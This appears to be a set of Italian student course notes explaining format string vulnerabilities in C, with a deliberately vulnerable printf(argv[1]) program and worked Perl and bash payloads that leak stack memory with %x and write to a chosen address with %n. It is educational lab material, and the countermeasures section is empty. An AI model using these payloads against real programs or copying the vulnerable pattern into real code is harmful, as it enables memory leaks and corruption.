# Format String bugs
| [Torna su](/binary-vulnerabilities/README.md)|
|------------------------------|
> **Prerequisiti**
>
> [Assunzioni del corso](/Assumptions.md)
>
> [Assembly x86](/x86/x86_ISA.md)
> 
> [ABI](/x86/x86_ABI.md)
> 
> [Binari ELF](/x86/abi/ELFs.md)
>
> [Chiamata di funzione _cdecl](/x86/abi/FunctionCall.md)
>
> [Debugging](/x86/Debugging.md)
>
> [Buffer overflows](./StackSmashing.md)

## Introduzione

La **Format String** è la stringa che definisce come formattare un output che include delle variabili (un output "variabilizzato"): nell'esempio sotto, "%x %d AAA\n" è la format string:
```
#include <stdio.h>
void main () {
int i = 10;
printf("%x %d AAA\n", i, i);
}
```
L'elenco dei **segnaposto** è il seguente:
- `%d` o `%i` decimale
- `%u` decimal senza segno
- `%o` unsigned octal, numero composto solo da cifre da 0 a 7 e non può essere negativo
- `%X` o `%x` esadecimale senza segno
- `%c` carattere
- `%s` stringa (char*), stampa finché non trova \0

La format string è usata in tutte le funzioni di stampa, quindi oltre `printf` anche `fprintf`, `sprintf`, `snprintf`...

Consideriamo (ma vale anche per tutte le funzioni di print) la funzione `snprint`, progettata appunto per non essere vulnerabile ai buffer overflows:
> snprintf(char *BUFFER_IN_CUI_STAMPARE, size_t SIZE_DEL_BUFFER, const char *FORMAT_STRING, arg1, arg2, ...)

Durante l'esecuzione, il comportamento usuale è quello della classica chiamata di funzione: i parametri vengono pushati sullo stack da destra a sinistra e viene eseguita la chiamata. Quindi lo stack sarà come segue:
```
snprintf(buf, 250, "%i %i %i", a, b, c);
```
```
INDIRIZZI ALTI

|----------------------| 
|          c           | %i
|----------------------| 
|          b           | %i
|----------------------| 
|          a           | %i
|----------------------|
|      *"%i %i %i"     |
|----------------------|
|         250          |
|----------------------|
|         *buf         |
|----------------------| 

INDIRIZZI BASSI
```
In questo esempio, è stata dichiarata una forma string con 3 argomenti, quindi `snprintf` si aspetta 3 valori interi sullo stack, e infatti leggerà questi.

Vediamo ora:
```
snprintf(buf, 250, "%x %x %x");
```
```
INDIRIZZI ALTI

|----------------------| 
|          roba        | %x
|----------------------| 
|          roba        | %x
|----------------------| 
|          roba        | %x
|----------------------|
|      *"%x %x %x"     |
|----------------------|
|         250          |
|----------------------|
|         *buf         |
|----------------------| 

INDIRIZZI BASSI
```
Anche in questo esempio `snprintf` andrà a leggere i 3 argomenti pushati sullo stack a causa di come è definita la format string, peccato che questi siano il contenuto di quello che già c'era sullo stack! Di fatto stiamo printando il contenuto attuale dello stack (printando in esadecimale abbiamo esattamente il contenuto della memoria).

> **Nota bene**: qual è la posizione di buffer? **_Dipende dal programma_**: .data, .bss, stack o heap

> **Nota bene**: qual è la posizione della format string? **_Dipende dal programma_**:
> - se viene dichiarata come stringa letterale nel codice: .rodata
> - se viene dichiarata come contenuto di una variabile locale: stack
> - se viene passata come input di una scanf per essere salvata come variabile locale: stack
> - se viene passata tramite argv[]: stack, nella parte finale (indirizzi alti) caricata a runtime
> - se viene dichiarata come variabile globale: .data

## Leggere lo stack
Consideriamo il codice:
```
//vuln.c
#include <stdio.h>

int main (int argc, char* argv[]) {
        printf(argv[1]);
        return 0;
}

```
La format string è sullo stack. Possiamo passare a questo codice una forma string che vada a leggere "indietro sullo stack" finché non ritroviamo la format string stessa! (instanziata all'inizio in argv[]) riconoscendola come flag:
```
$ ./vuln "AAAA %x %x ... %x"
buffer: AAAA b7ff0ae0 b7ffddfd ... 41414141
# senso di lettura: indirizzi bassi --> indirizzi alti
# 41414141 è AAAA in esadecimale
```
Ho messo tanti segnaposto quanti ne bastano per raggiungere la format string salvata sullo stack (che riconosco dal valore esadecimale). Ho di fatto stampato tutto lo stato dello stack. Graficamente:
```
INDIRIZZI ALTI

|----------------------| 
|        %x%x%x%x      | 
|----------------------| <--------------| qua, cosi che stampi anche 41414141
|          AAAA        |                |
|----------------------| <-------|      |
|          roba        | %x      |      |
|----------------------|         |      |
|          ...         |         |      |
|----------------------|         |      | fino a
|          roba        | %x      |      |
|----------------------|         |      |
|          roba        | %x      |      |  
|----------------------|         |      | lettura da qua
| *"AAAA %x %x ... %x" |         |      
|----------------------|---------|

INDIRIZZI BASSI
```
Un metodo piu efficace è usare il segnaposto `%N$x` (**_stampa solo la N variabile nel formato `%x`_**) (è proprio parte del C):
```
$ ./vuln "%x %x %x"
b7ff0590 804849b b7fd5ff4

$ ./vuln "%3\$x" 
b7fd5ff4
```
Infine, con un semplice bash script possiamo migliorare la lettura:
```
$ for i in $(seq 1 150); do   echo -e "$i $(./vuln.c.o "AAAB %${i}\$x")"; done

1 AAAB f7fa4e34
2 AAAB 0
3 AAAB f7d98cb9
4 AAAB 2
...
146 AAAB 41006f2e
147 AAAB 20424141
...
```
Nelle righe 146-147, troviamo il flag:

> 146 AAAB **41**006f2e
>
> 147 AAAB 20**424141**
>
> ricorda che **x86 è little endian** e stai leggendo lo stack **dal basso verso l'alto**.

Possiamo usare questa tecnica per fare information leakage e cercare informazioni rilevanti in memoria.

## Scrivere sullo stack
Consideriamo ora il segnaposto `%n`: 
> scrive, all'indirizzo fornito com argomento, il numero di caratteri stampati dalla `printf`. Il numero di caratteri **è quello stampato**, non quello della format string
```
int target;
printf("AAAAA", &target);
//target == 5
```

Torniamo al codice sopra: se lanciamo di nuovo l'esecuzione dandogli come argomento una forma string contenente `%n`;
```
$ ./vuln.o "AAAA %x %x %x"
AAAA F7FA4E34 0 F7D98CB9h

$ ./vuln.c.o "AAAA %x %n %x"
Segmentation fault (core dumped)
```
L'idea non è a caso: con `%n` è stata tentata la scrittura di un valore (il numero di caratteri stampati) all'indirizzo 0 (il valore letto dallo stack e interpretato dal segnaposto `%n`).

Come exploitare questo comportamento?
1. mettere sullo stack l'indirizzo della cella target da modificare
2. usare `%x` e `%N\$x` per trovare **dove si trova** questo indirizzo
3. data N la posizione (dell'indirizzo) trovata al punto 2, usare `%N\$n` per caricare un valore nella cella target (mi spiego meglio: sai che l'indirizzo target è ad una certa posizione N, usando `\n` vai a caricare il count di tutto quello che hai stampato all'interno proprio di quell'indirizzo). 
Ok, spiegato così so già che tra 5 minuti me lo dimentico, serve uno schema. Torniamo qua:
```
INDIRIZZI ALTI

        |----------------------| 
        |        %x%x%x%x      | 
        |----------------------| 
        |          AAAA        | numero N               
|------>|----------------------| 
|       |          robaN-1     | %x, numero N-1     
|       |----------------------|         
|       |          ...         |         
|       |----------------------|         
|       |          roba2       | %x, numero 2      
|       |----------------------|         
|       |          roba1       | %x, numero 1    
|       |----------------------|         
--------| *"AAAA %x %x ... %x" |             
        |----------------------|

INDIRIZZI BASSI
```
Se lancio il comando `$ ./vuln "AAAA %3\$x"` stampo roba1, se lancio `$ ./vuln "AAAA %2\$x"` stampo roba2, se lancio `$ ./vuln "AAAA %N-1\$x"` stampo robaN-1 (ricorda che funziona uguale anche senza AAAA, cioè AAAA serve solo come flag, e ovviamente essendo parte della format string che usiamo per stampare i valori esadecimali viene stampata anche AAAA).

Ora arriviamo a `$ ./vuln "AAAA %N\$x"`, che stampa AAAA (sperando sia allineata, altrimenti basta aggiungere qualche altro carattere, esempio "AAAA00 %N+1\$x" in modo che le quattro AAAA vengano "spinte" piu in alto sullo stack ma siano esattamente allineate secondo il giusto offset).
> Ricorda: lo stack, come tutta la memoria, è indirizzata al byte, ma noi stiamo interpretando questi come indirizzi di registri da 4 byte: è il modo in cui la stiamo usando noi.
> 
> Inoltre, ricorda che x86 è Little Endian

Trovato N, se lanciamo `$ ./vuln "AAAA %N\$n"` non stiamo piu stampando con `\x`, ma stiamo prendendo AAAA come fosse un indirizzo di memoria e andiamo a mettere dentro esso il numero di caratteri stampanti dalla funzione printf. Immagina ora che AAAA sia un indirizzo di memoria valido: stiamo caricando direttamente in 0x41414141 (AAAA) un valore!

### Domanda 1: in pratica, come scrivere un indirizzo sullo stack usando solo una format string? Fin'ora l'unica cosa che abbiamo scritto è AAAA
Per facilitarci, useremo ~Python~ Perl per generare caratteri non printabili:
```
$ ./vuln "$(perl -e 'print "AAAA%1\$n" ')"
```
> Nelle slides del corso, si fa riferimento all'utilizzo di Python:
>```
> $ ./vuln "`python -c 'print "AAAA%2\$n"'`"
>
> // In Linux, quando scrivi $comando1 "argomento `comando2`" è come se stessi scrivendo
> // $comando1 "argomento output comando2"
> // - -c : esegue direttamente l'istruzione (senza sorgente)
> // - print : stampa caratteri
>  
> ```
> Il supporto a python2 è stato interrotto nel 2020 (questa versione di python). Ma usando python3:
> ```
> $ ./vuln "`python3 -c 'print("AAAA %3$n ")'`"
> // In Linux, quando scrivi $comando1 "argomento `comando2`" è come se stessi scrivendo
> // $comando1 "argomento output comando2"
> ```
> il comando sopra NON GENERA raw bytes, bensì caratteri Unicode che vengono interpretati, di conseguenza cambia il valore dell'indirizzo. Facciamo che usiamo perl, che stampa bytes
> grezzi esattamente come li abbiamo definiti.

Quindi, per stampare lo specifico **indirizzo target 0xBFFFFF6CC** (ad esempio):
```
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF %1\$n" ')"
```
### Domanda 2: come troviamo il target sullo stack?
La risposta è: dipende dalla funzione di stampa che stiamo cercando di exploitare. Continuiamo ad usare l'eseguibile vuln, che usa `printf()`: come già descritto sopra, possiamo cercare l'indirizzo target usando il `for` o istruzioni usate sopra per stampare offset per offset. Ad esempio:
```
...
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF %150\$x "')"
▒▒▒▒ fff6cc00
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF %151\$x "')"
▒▒▒▒ 312520bf
...
```
Mh, l'indirizzo lo abbiamo trovato ma non è allineato, la situazione al momento è questa:
```
INDIRIZZI ALTI

        |-------------------------------| 
        |        %x%x%x%x               | 
        |-------------------------------| 
        |       \31\25\20\bf            | %x, numero 151               
|------>|-------------------------------| 
|       |       \ff\f6\cc\00            | %x, numero 150     
|------>|-------------------------------|         
|       |          ...                  | altre 149 celle            
|       |-------------------------------|         
--------| *"\xCC\xF6\xFF\xBF %151\$x "  |          
        |-------------------------------|

INDIRIZZI BASSI
```
Aggiungiamo un carattere a caso in coda in modo shiftare tutto verso il basso di 1 byte (la stringa è più grande, occupa più spazio quindi viene allocato un pezzo di stack in più per essa verso il basso):
```
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF\01 %151\$x "')"
▒▒▒▒ 31252001
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF\01 %150\$x "')"
▒▒▒▒ bffff6cc 
```
```
INDIRIZZI ALTI

        |-------------------------------| 
        |        %x%x%x%x               | 
        |-------------------------------| 
        |       \31\25\20\01            | %x, numero 151               
|------>|-------------------------------| 
|       |       \bf\ff\f6\cc\           | %x, numero 150     
|------>|-------------------------------|         
|       |          ...                  | altre 149 celle            
|       |-------------------------------|         
--------| *"\xCC\xF6\xFF\xBF %151\$x "  |          
        |-------------------------------|

INDIRIZZI BASSI
```
Perfetto! ora se lanciamo:
```
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF\01 %150\$n "')"
Segmentation fault (core dumped)
$ sudo dmesg
...
[65942.587715] vuln[104423]: segfault at bffff6cc ip 00000000f7dd418f sp 00000000ffffc370 
error 6 in libc.so.6[f7d97000+187000] likely on CPU 1 (core 1, socket 0)
...
```
è stata tentata un'operazione di upload all'indirizzo target!
> **Nota bene**: error 6 nei log di dmesg significa PROT_WRITE su una pagina senza permesso di scrittura.

> Nelle slides del corso viene proposto anche un altro exploit
> ### bla bla guarda stackoverflow

### Domanda 3: con %n possiamo scrivere solo il numero di caratteri che abbiamo stampato fin'ora. Come possiamo quindi stampare un numero arbitrario a nostra scelta?
Useremo il segnaposto `%c` e la _minimum field width_: in pratica con il comando:
```
printf("|%050c|\n", 0x44);
```
otteniamo la stringa `|0000000000000000000000000000000000000000000000000D|`
> Sintassi format string `"%050c"`:
> - % : inizio della specifica
> - 0 : flag usato per il padding (in questo caso mette 50 0. Potrebbe anche essere un semplice spazio)
> - 50 : il numero di flag (la cosiddetta _field width_, larghezza di campo)
> - c: carattere di conversione, il terminatore del padding. In questo caso è 0x44, cioè D in hex.

Quindi di base l'idea è che per caricare un valore in target devo stampare una stringa con _**tanti caratteri tali che il loro numero totale sia il valore stesso**_ da caricare. Voglio caricare 1000 in target? L'output generato deve essere lungo 1000 caratteri in totale.

#### Esempio con vuln.c
Se lancio `$ ./vuln "$(perl -e 'print "%1000c\xCC\xF6\xFF\xBF\01%150\$n"')"` quello che sto facendo è "carica 1005 dentro 0xBFFFFF6CC"
```
" %1000c   \xCC   \xF6   \xFF   \xBF   \01           %150\$n "
 |------| |----| |----| |----| |----| |---|
   1000     +1     +1     +1     +1    +1    = 1005
```
> I 1000 caratteri li ho messi "prima" in modo da non postare target dalla sua posizione nello spazio sullo stack allocato ad argv[], così %150\$n punta proprio al target definito prima.

#### Esempio con vuln3.c

## Contromisure
## Conclusioni

---
Fonti:
- Slides e lezioni del corso
- [La mia figuraccia su StackOverflow](https://stackoverflow.com/questions/79729278/trying-to-exploit-the-stack-content-with-a-format-string-but-i-cant-understand/79729904?noredirect=1#comment140654303_79729904)




